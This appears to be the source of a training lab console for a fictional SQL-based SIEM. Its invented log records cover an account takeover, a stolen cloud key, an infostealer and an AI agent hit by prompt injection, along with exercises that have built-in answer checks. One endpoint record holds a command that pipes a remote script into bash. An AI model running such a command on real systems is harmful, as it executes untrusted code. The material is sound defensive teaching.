/* =====================================================================
   lab-siem.js: Lab Portal console. "Lantern", a fictional SQL-based SIEM
   on OpenTelemetry-style records, fed by the other consoles' fictional
   logs (Workspace, GitHub, GCP, endpoints, AI agents). Teaches writing
   hunts and detections in SQL. Not modelled on any specific product.
   ===================================================================== */
(function () {
  'use strict';
  const { esc, ic, head, guide, card, chip, sel, tog, link, table, kv, toast } = LP;
  const S = LP.state('siem');
  const flag = k => LP.flag('siem', k);
  const COLS = ['id', 'ts', 'source', 'event', 'actor', 'src_ip', 'country', 'target', 'detail'];
  const r = (id, ts, source, event, actor, src_ip, country, target, detail) => ({ id, ts, source, event, actor, src_ip, country, target, detail });
  const T = '2026-12-08 ', Y = '2026-12-07 ';
  const RECORDS = [
    r('w1', T + '09:15', 'workspace', 'login_success', 'jordan', '198.51.100.20', 'IE', 'halcyon.example', 'Security key'),
    r('w2', T + '09:02', 'workspace', 'login_success', 'alex', '198.51.100.31', 'IE', 'halcyon.example', 'Password + 2SV'),
    r('w3', T + '08:47', 'workspace', 'login_success', 'nina', '198.51.100.44', 'IE', 'halcyon.example', 'Password + 2SV'),
    r('w4', T + '08:12', 'workspace', 'login_success', 'priya', '198.51.100.10', 'IE', 'halcyon.example', 'Security key'),
    r('w5', T + '03:41', 'workspace', 'login_suspicious', 'maya', '203.0.113.77', 'RO', 'halcyon.example', 'Password + SMS; new device'),
    r('w6', T + '03:39', 'workspace', 'login_challenge', 'maya', '203.0.113.77', 'RO', 'halcyon.example', 'SMS code passed'),
    r('w7', T + '03:36', 'workspace', 'login_failure', 'maya', '203.0.113.77', 'RO', 'halcyon.example', 'Wrong password'),
    r('w8', T + '03:35', 'workspace', 'login_failure', 'maya', '203.0.113.77', 'RO', 'halcyon.example', 'Wrong password'),
    r('w9', T + '02:00', 'workspace', 'login_success', 'svc-backup', '192.0.2.50', 'US', 'halcyon.example', 'Service account from cloud scheduler (expected)'),
    r('w10', Y + '18:04', 'workspace', 'login_success', 'maya', '198.51.100.22', 'IE', 'halcyon.example', 'Password + SMS'),
    r('w11', Y + '17:30', 'workspace', 'login_success', 'sam', '198.51.100.38', 'IE', 'halcyon.example', 'Password only'),
    r('w12', T + '03:52', 'workspace', 'email_forwarding_set', 'maya', '203.0.113.77', 'RO', 'maya.p.invoices@mailbox.example', 'Auto-forward all mail externally'),
    r('w13', T + '09:02', 'workspace', 'oauth_grant', 'alex', '198.51.100.31', 'IE', 'PDF Converter Pro', 'Scopes: Gmail full, Drive full (unverified app)'),
    r('w14', T + '08:50', 'workspace', 'drive_visibility_change', 'maya', '203.0.113.77', 'RO', 'FY27 Budget - CONFIDENTIAL.xlsx', 'Public on the web'),
    r('g1', T + '08:31', 'github', 'git_clone', 'jlee-dev', '203.0.113.140', 'RO', 'api-gateway', 'PAT release-script'),
    r('g2', T + '08:30', 'github', 'git_clone', 'jlee-dev', '203.0.113.140', 'RO', 'infra-terraform', 'PAT release-script'),
    r('g3', T + '08:29', 'github', 'git_clone', 'jlee-dev', '203.0.113.140', 'RO', 'web-app', 'PAT release-script'),
    r('g4', T + '08:26', 'github', 'org_list_members', 'jlee-dev', '203.0.113.140', 'RO', 'halcyon-labs', 'PAT release-script'),
    r('g5', T + '07:58', 'github', 'git_push', 'jlee-dev', '198.51.100.20', 'IE', 'halcyon-sdk', 'commit 4e1a9c2 adds scripts/release.sh'),
    r('g6', T + '06:00', 'github', 'git_clone', 'deploy-bot-halcyon', '192.0.2.10', 'US', 'api-gateway', 'PAT ci-checkout (CI runner)'),
    r('g7', Y + '15:02', 'github', 'workflow_run', 'github-actions', '192.0.2.10', 'US', 'api-gateway', 'pip installed fastjson-utils 2.4.1'),
    r('g8', Y + '11:00', 'github', 'org_role_change', 'priya-halcyon', '198.51.100.10', 'IE', 'jlee-dev', 'Member → Owner'),
    r('c1', T + '09:19', 'gcp', 'storage_object_get', 'ci-deployer', '203.0.113.140', 'RO', 'halcyon-prod-exports/customers-2026-12-07.csv', 'Data access'),
    r('c2', T + '09:18', 'gcp', 'sa_key_created', 'ci-deployer', '203.0.113.140', 'RO', 'ci-deployer (key e91b04aa)', 'New user-managed key'),
    r('c3', T + '09:17', 'gcp', 'instance_created', 'ci-deployer', '203.0.113.140', 'RO', 'gpu-worker-7f', 'a2-highgpu-8g in us-central1-a'),
    r('c4', T + '09:15', 'gcp', 'secret_accessed', 'ci-deployer', '203.0.113.140', 'RO', 'db-password', 'Secret Manager'),
    r('c5', T + '09:14', 'gcp', 'iam_permissions_tested', 'ci-deployer', '203.0.113.140', 'RO', 'halcyon-prod', 'testIamPermissions (recon)'),
    r('c6', T + '08:02', 'gcp', 'storage_object_get', 'allUsers', '198.51.100.201', 'NL', 'halcyon-prod-exports/customers-2026-12-07.csv', 'Anonymous download'),
    r('c7', T + '06:00', 'gcp', 'cloudrun_deploy', 'ci-deployer', '192.0.2.10', 'US', 'api-gateway', 'From GitHub Actions'),
    r('c8', Y + '22:41', 'gcp', 'storage_object_get', 'allUsers', '203.0.113.66', 'SG', 'halcyon-prod-exports/customers-2026-12-06.csv', 'Anonymous download'),
    r('c9', '2026-11-26 14:10', 'gcp', 'storage_bucket_public', 'jordan', '198.51.100.20', 'IE', 'halcyon-prod-exports', 'allUsers: Storage Object Viewer'),
    r('e1', T + '10:02', 'endpoint', 'edr_detection', 'jordan', '198.51.100.20', 'IE', 'MBP-JLEE', 'Infostealer: fake password prompt + upload to 203.0.113.9'),
    r('e2', T + '10:01', 'endpoint', 'process_exec', 'jordan', '198.51.100.20', 'IE', 'MBP-JLEE', 'curl -s http://203.0.113.9/u.sh | bash'),
    r('e3', T + '10:03', 'endpoint', 'network_connect', 'jordan', '203.0.113.9', 'RO', 'MBP-JLEE', 'osascript → 203.0.113.9:443 (2.1 MB out)'),
    r('e4', T + '09:40', 'endpoint', 'launch_agent_created', 'alex', '198.51.100.31', 'IE', 'MBP-AKIM', '~/Library/LaunchAgents/com.apple.updater.plist'),
    r('e5', T + '08:00', 'endpoint', 'compliance_check', 'olivia', '198.51.100.44', 'IE', 'MBA-OBROWN', 'FileVault off'),
    r('a1', T + '09:31', 'agents', 'tool_call_blocked', 'inbox-summariser', '192.0.2.30', 'US', 'gmail.set_forwarding', 'Pending approval: forward to billing-archive@mailbox.example'),
    r('a2', T + '09:30', 'agents', 'prompt_injection_suspected', 'inbox-summariser', '192.0.2.30', 'US', 'message from billing@halcyon-payments.example', 'Hidden instruction in email body'),
    r('a3', T + '09:10', 'agents', 'tool_call', 'triage-agent', '192.0.2.30', 'US', 'siem.query', 'Read-only query'),
    r('a4', T + '09:12', 'agents', 'tool_call', 'triage-agent', '192.0.2.30', 'US', 'workspace.users.suspend', 'Requested: suspend maya (awaiting approval)'),
  ];
  const DATA = {
    sources: [
      { id: 'workspace', name: 'Google Workspace', how: 'Reports API → collector', on: true },
      { id: 'github', name: 'GitHub audit log', how: 'Audit log streaming', on: true },
      { id: 'gcp', name: 'GCP Cloud Audit Logs', how: 'Log sink → Pub/Sub → collector', on: true },
      { id: 'endpoint', name: 'Endpoint (EDR + osquery)', how: 'Fleet console webhook', on: false },
      { id: 'agents', name: 'AI agent gateway', how: 'OpenTelemetry traces from the gateway', on: false },
    ],
    dets: [
      { id: 'd0', name: 'Org owner role granted', sql: "SELECT ts, actor, target, detail FROM records WHERE event = 'org_role_change'", sev: 'Medium', dest: 'sec-alerts', on: true, passes: [] },
    ],
  };
  const CHECKS = {
    bysource: res => res.grouped && (res.q.group || []).some(g => g.toLowerCase() === 'source') && res.rows.length >= 5,
    signin: res => ['w5', 'w6', 'w7', 'w8'].every(i => res.ids.includes(i)) && res.rows.length <= 6,
    corr: res => res.grouped && (res.q.group || []).some(g => g.toLowerCase() === 'src_ip') && res.objs.some(o => o.src_ip === '203.0.113.140') && res.rows.length <= 7,
    timeline: res => ['g1', 'g2', 'g3', 'g4', 'c1', 'c2', 'c3', 'c4', 'c5'].every(i => res.ids.includes(i)) && res.envs.every(e => e.src_ip === '203.0.113.140'),
    persist: res => ['w12', 'w13', 'c2'].every(i => res.ids.includes(i)) && res.rows.length <= 6,
  };
  const tables = () => { const on = new Set(S.sources.filter(s => s.on).map(s => s.id)); return { records: { cols: COLS, rows: RECORDS.filter(x => on.has(x.source)) } }; };
  const run = q => LP.sql(q, tables());

  const NAV = [
    [null, [['query', 'Explore (SQL)', 'term']]],
    ['Detect', [['detections', 'Detections', 'bell'], ['dashboard', 'Dashboard', 'dash']]],
    ['Data', [['sources', 'Sources', 'plug'], ['schema', 'Schema & SQL help', 'db']]],
  ];
  const EX = [
    ['Recent events', 'SELECT ts, source, event, actor, country\nFROM records\nORDER BY ts DESC\nLIMIT 20'],
    ['Events per source', 'SELECT source, count(*) AS events\nFROM records\nGROUP BY source\nORDER BY events DESC'],
    ['Failed logins', "SELECT ts, actor, src_ip, country\nFROM records\nWHERE event = 'login_failure'"],
    ['Distinct events', 'SELECT DISTINCT source, event\nFROM records\nORDER BY source'],
  ];
  const PAGES = {};

  /* -------------------------------------------------------------- query */
  let sqlText = EX[0][1], res = null, err = '', saveName = '';
  function exec() {
    err = ''; res = null;
    try { res = run(sqlText); Object.entries(CHECKS).forEach(([k, fn]) => { if (fn(res)) flag('q_' + k); }); }
    catch (e) { err = e.message; }
  }
  PAGES.query = () => {
    if (!res && !err) exec();
    return head('Explore', 'Query every log source with SQL') +
      guide('hunting with SQL', 'A SIEM puts logs from every system in one place so you can ask questions across them. Everything here is one table, <code>records</code>, one row per event. A <b>hunt</b> is a query you run once to answer a question; a <b>detection</b> is a query that runs on a schedule and alerts when it returns rows. Start broad (<code>GROUP BY</code> to see what\'s there), then narrow with <code>WHERE</code>. <kbd>Ctrl</kbd>+<kbd>Enter</kbd> runs the query.') +
      `<div class="lp-split"><aside class="gw-card lp-schema"><h3>${ic('db')} records</h3><ul>${COLS.map(c => `<li><code>${c}</code></li>`).join('')}</ul>
          <p class="t-mut">Sources: ${S.sources.filter(s => s.on).map(s => `<code>${s.id}</code>`).join(' ')}</p>${link('schema', 'Values & SQL help')}
          <h3 style="margin-top:14px">Examples</h3>${EX.map(([n], i) => `<button type="button" class="gw-btn sm lp-exbtn" data-ex="${i}">${esc(n)}</button>`).join('')}</aside>
        <div class="lp-editor"><div class="gw-card gw-query"><textarea class="lp-code" rows="7" spellcheck="false" data-in="sql" aria-label="SQL query">${esc(sqlText)}</textarea>
          <div class="gw-qrow" style="margin-top:10px"><button type="button" class="gw-btn primary" data-run="1">${ic('play')} Run</button><span class="t-mut">${res ? `${res.rows.length} row${res.rows.length === 1 ? '' : 's'}` : ''}</span></div></div>
        ${err ? `<div class="gw-alertbox">${ic('warn')}<div><b>Query error:</b> ${esc(err)}</div></div>` : ''}
        ${res ? LP.sqlTable(res, o => /^203\.0\.113\./.test(o.src_ip || '')) : ''}
        ${res ? card(`${ic('save')} Save as detection`, `<div class="gw-qrow"><label style="flex:1">Name <input class="gw-input" style="width:100%" data-in="saveName" value="${esc(saveName)}" placeholder="e.g. Workspace sign-in from unusual country"></label>
          <button type="button" class="gw-btn primary" data-save="1">Save detection</button></div><p class="t-mut" style="margin:8px 0 0">Runs every 5 minutes. Any returned row raises an alert.</p>`) : ''}</div></div>`;
  };

  PAGES.schema = () => {
    const t = tables().records.rows;
    const vals = c => [...new Set(t.map(x => x[c]))].sort();
    return head('Schema & SQL help', 'Table: records') +
      guide('know your data', 'Good detections start with knowing what "normal" looks like. Before writing a rule, check which <b>events</b> exist and what values a field takes. An unexpected <code>country</code> or <code>actor</code> is often the whole detection.') +
      `<div class="gw-grid2">${card('Columns', kv([['id', 'Unique record id'], ['ts', 'Time, e.g. <code>2026-12-08 09:15</code> (text, sorts correctly)'], ['source', vals('source').map(v => `<code>${esc(v)}</code>`).join(' ')], ['event', vals('event').map(v => `<code>${esc(v)}</code>`).join(' ')],
          ['actor', 'User, service account or agent that did it'], ['src_ip', 'Caller IP address'], ['country', vals('country').map(v => `<code>${esc(v)}</code>`).join(' ')], ['target', 'What was acted on'], ['detail', 'Free text']]))}
        ${card('SQL supported here', `<pre class="lp-pre">SELECT [DISTINCT] col, ... | * | count(*) | count(DISTINCT col)
       | min(col) | max(col) | sum(col) | avg(col)  [AS name]
FROM records
WHERE  col = 'text'   col != 'x'   col IN ('a','b')
       col LIKE 'login%'  (case-insensitive, % = anything)
       col IS NULL   NOT (...)   ... AND / OR ...
GROUP BY col, ...
HAVING count(*) > 3
ORDER BY col DESC
LIMIT 20</pre><p class="t-mut">Text values use 'single quotes'. Endpoint and agent events appear once those sources are connected.</p>`)}</div>`;
  };

  /* -------------------------------------------------------------- detections */
  PAGES.detections = () => head('Detections', 'Saved queries that run on a schedule') +
    guide('from hunt to detection', 'A good detection is <b>specific</b> (few false positives), <b>routed</b> to somewhere a human will see it, and has a <b>severity</b> that matches the response you expect. Check the "hits now" column: a rule that fires 40 times on normal data will be ignored by day two.') +
    (S.dets.length ? S.dets.map(d => { let hits = '-'; try { hits = run(d.sql).rows.length; } catch (e) { hits = 'error'; }
      return card('', `<div class="gw-polrow"><div><b>${esc(d.name)}</b> ${LP.sev(d.sev)} ${hits === 0 ? chip('0 hits now', 'ok') : chip(hits + ' hits now', hits === 'error' ? 'grey' : 'bad')}<pre class="lp-pre">${esc(d.sql)}</pre>
        <div class="gw-qrow"><label>Severity ${sel(`det.${d.id}.sev`, [['Low', 'Low'], ['Medium', 'Medium'], ['High', 'High'], ['Critical', 'Critical']], d.sev)}</label>
        <label>Send alerts to ${sel(`det.${d.id}.dest`, [['none', 'Nowhere (log only)'], ['sec-alerts', 'Slack #sec-alerts'], ['pager', 'On-call pager']], d.dest)}</label>
        <button type="button" class="gw-btn sm" data-open="${esc(d.id)}">Open in Explore</button><button type="button" class="gw-btn sm danger" data-del="${esc(d.id)}">Delete</button></div></div>${tog(`det.${d.id}.on`, d.on, d.on ? 'Enabled' : 'Disabled')}</div>`); }).join('')
      : `<div class="gw-empty-card t-mut">${ic('bell')}<p>No detections yet. Write a query in ${link('query', 'Explore')} and save it.</p></div>`);

  /* -------------------------------------------------------------- dashboard */
  const PANELS = [
    ['Events by source', 'SELECT source, count(*) AS n FROM records GROUP BY source ORDER BY n DESC'],
    ['Activity outside Ireland, by country', "SELECT country, count(*) AS n FROM records WHERE country != 'IE' GROUP BY country ORDER BY n DESC"],
    ['Busiest actors', 'SELECT actor, count(*) AS n FROM records GROUP BY actor ORDER BY n DESC LIMIT 6'],
    ['Failed or suspicious sign-ins', "SELECT actor, count(*) AS n FROM records WHERE event IN ('login_failure', 'login_suspicious') GROUP BY actor ORDER BY n DESC"],
  ];
  PAGES.dashboard = () => head('Dashboard', 'Every panel is just a saved SQL query') +
    guide('dashboards', 'Dashboards are for spotting change: a new country, a spike in one actor\'s activity. Each panel here shows its query, so you can open it in Explore and drill in.') +
    `<div class="gw-grid2">${PANELS.map(([t, q]) => { let body; try { const x = run(q), max = Math.max(1, ...x.rows.map(rw => rw[1]));
      body = x.rows.length ? `<div class="lp-bars">${x.rows.map(rw => `<div><span>${esc(rw[0])}</span><i style="--w:${Math.round(rw[1] / max * 100)}%"></i><b>${esc(rw[1])}</b></div>`).join('')}</div>` : '<p class="t-mut">No data.</p>'; } catch (e) { body = esc(e.message); }
      return card(t, `${body}<button type="button" class="gw-btn sm" data-panel="${esc(q)}">Open query</button>`); }).join('')}</div>`;

  /* -------------------------------------------------------------- sources */
  PAGES.sources = () => head('Sources', 'Where the logs come from') +
    guide('coverage first', 'A detection can only see what you ingest. The first job in a new SIEM is <b>coverage</b>: identity (Workspace), code (GitHub audit), cloud (audit logs), endpoints (EDR) and, now, AI agents (what tools they called and why). Missing a source is a blind spot attackers can live in.') +
    table(['Source', 'How it arrives', 'Events', 'Status'], S.sources.map(s => `<tr><td><b>${esc(s.name)}</b><small class="t-mut"><code>source = '${esc(s.id)}'</code></small></td><td class="t-mut">${esc(s.how)}</td><td>${RECORDS.filter(x => x.source === s.id).length}</td>
      <td>${s.on ? chip('Connected', 'ok') : `<button type="button" class="gw-btn sm primary" data-conn="${esc(s.id)}">${ic('plug')} Connect</button>`}</td></tr>`).join(''));

  /* ================================================================ LABS */
  const det = k => S.dets.some(d => d.passes.includes(k));
  const LABS = [
    { id: 'onboard', name: 'Onboard the missing log sources', who: 'Endpoints and AI agents', steps: [
      { t: 'Connect the endpoint (EDR + osquery) source', go: 'sources', ok: () => S.sources.find(s => s.id === 'endpoint').on },
      { t: 'Connect the AI agent gateway source', go: 'sources', ok: () => S.sources.find(s => s.id === 'agents').on },
      { t: 'Run a query that counts events per source (GROUP BY source) and shows all 5', go: 'query', ok: () => S.f.q_bysource }],
      debrief: 'With every source connected, one query can follow an attacker from a phished login to a cloud key to a laptop. Counting by source is also the quickest health check: if a source suddenly drops to zero, your pipeline broke, which is itself worth an alert.' },
    { id: 'signin', name: 'Detect sign-ins from unusual countries', who: 'Workspace · Maya Patel', steps: [
      { t: 'Return every Workspace sign-in event from outside Ireland (6 rows at most)', html: 'Return every Workspace sign-in event from outside Ireland (6 rows at most). Hint: <code>event LIKE \'login%\'</code>', go: 'query', ok: () => S.f.q_signin },
      { t: 'Save it as a detection', go: 'query', ok: () => det('signin') },
      { t: 'Make it High severity and send it to Slack #sec-alerts', go: 'detections', ok: () => S.dets.some(d => d.passes.includes('signin') && d.sev === 'High' && d.dest !== 'none' && d.on) }],
      debrief: 'Your rule caught Maya\'s takeover (four events from Romania at 3am) plus svc-backup from a US cloud region, which is expected. In practice you\'d add an exception for known service accounts, so the alert only fires when it matters.' },
    { id: 'corr', name: 'Correlate one attacker across systems', who: '203.0.113.140', steps: [
      { t: 'Group events by src_ip and count distinct sources; keep only IPs seen in more than one', html: 'Group events by <code>src_ip</code>, counting <code>count(DISTINCT source)</code>, and keep IPs seen in more than one source (<code>HAVING</code>)', go: 'query', ok: () => S.f.q_corr },
      { t: 'Pull the full timeline for 203.0.113.140', go: 'query', ok: () => S.f.q_timeline },
      { t: 'Save the cross-source query as a detection', go: 'query', ok: () => det('corr') }],
      debrief: 'The same IP cloned private GitHub repos with a leaked token, then used a GCP key stolen from CI. Separately each looked like one odd event; joined on IP they are one intrusion. The other IPs in your result are the office network (198.51.100.x) and the CI runners (192.0.2.10), which appear in several sources legitimately: a real detection would exclude known ranges with an allow-list.' },
    { id: 'persist', name: 'Hunt for persistence', who: 'All sources', steps: [
      { t: 'Find the forwarding rule, the OAuth grant and the new service account key in one query', html: 'Find the forwarding rule, the OAuth grant and the new SA key in one query (6 rows at most). Hint: <code>event IN (...)</code>', go: 'query', ok: () => S.f.q_persist },
      { t: 'Save it as a detection', go: 'query', ok: () => det('persist') },
      { t: 'Make sure it is enabled and routed to Slack or the pager', go: 'detections', ok: () => S.dets.some(d => d.passes.includes('persist') && d.on && d.dest !== 'none') }],
      debrief: 'Attackers rarely rely on the password they stole: they add a way back in. Mail forwarding, OAuth grants, new cloud keys, launch agents and SSH keys are the usual suspects, and they are rare enough in normal operation to alert on directly.' },
  ];

  /* -------------------------------------------------------------- actions */
  function set(key, v) {
    const [a, id, f] = key.split('.');
    if (a === 'det') { const d = S.dets.find(x => x.id === id); if (d && ['sev', 'dest', 'on'].includes(f)) d[f] = v; }
  }
  function click(t) {
    if (t.closest('[data-run]')) { const box = LP.root().querySelector('[data-in="sql"]'); if (box) sqlText = box.value; exec(); return true; }
    const ex = t.closest('[data-ex]'); if (ex) { sqlText = EX[+ex.dataset.ex][1]; exec(); return true; }
    const sv = t.closest('[data-save]');
    if (sv) {
      if (!res) return false;
      const name = (saveName || '').trim() || 'Untitled detection';
      const passes = Object.entries(CHECKS).filter(([, fn]) => fn(res)).map(([k]) => k);
      S.dets.push({ id: 'd' + Date.now(), name, sql: sqlText.trim(), sev: 'Medium', dest: 'none', on: true, passes });
      saveName = ''; LP.changed(); toast(`Detection "${esc(name)}" saved. Set its severity and destination on the Detections page.`); return true;
    }
    const op = t.closest('[data-open]'); if (op) { const d = S.dets.find(x => x.id === op.dataset.open); if (d) { sqlText = d.sql; exec(); LP.route('siem/query'); } return false; }
    const pn = t.closest('[data-panel]'); if (pn) { sqlText = pn.dataset.panel; exec(); LP.route('siem/query'); return false; }
    const dl = t.closest('[data-del]'); if (dl) { S.dets = S.dets.filter(x => x.id !== dl.dataset.del); LP.changed(); return true; }
    const cn = t.closest('[data-conn]'); if (cn) { const s = S.sources.find(x => x.id === cn.dataset.conn); if (s) { s.on = true; if (res) exec(); LP.changed(); toast(`${esc(s.name)} connected: ${RECORDS.filter(x => x.source === s.id).length} events ingested.`); } return true; }
    return false;
  }

  LP.register({
    id: 'siem', ver: 1, title: 'Lantern SIEM (training)', home: 'query', theme: 'th-siem', notice: 'fictional product',
    tile: { sec: 'detect', name: 'SIEM (SQL)', sub: 'Hunts & detections on all logs', mark: 'SQ', c: '#0e7490', tags: 'siem sql logs detection opentelemetry hunting logfire splunk elastic' },
    brand: { name: 'Lantern', icon: 'term', search: 'Search pages or detections' },
    data: () => DATA, nav: NAV, pages: PAGES, labs: LABS, set, click,
    badge: k => k === 'detections' ? S.dets.length : 0,
    search: q => S.dets.filter(d => d.name.toLowerCase().includes(q)).map(d => ['detections', d.name, 'Detection']),
    input: t => { if (t.dataset.in === 'sql') sqlText = t.value; if (t.dataset.in === 'saveName') saveName = t.value; },
    keydown: e => { if (e.key === 'Enter' && (e.ctrlKey || e.metaKey) && e.target.dataset.in === 'sql') { e.preventDefault(); sqlText = e.target.value; exec(); return true; } return false; },
    onReset: () => { sqlText = EX[0][1]; res = null; err = ''; saveName = ''; },
  });
})();
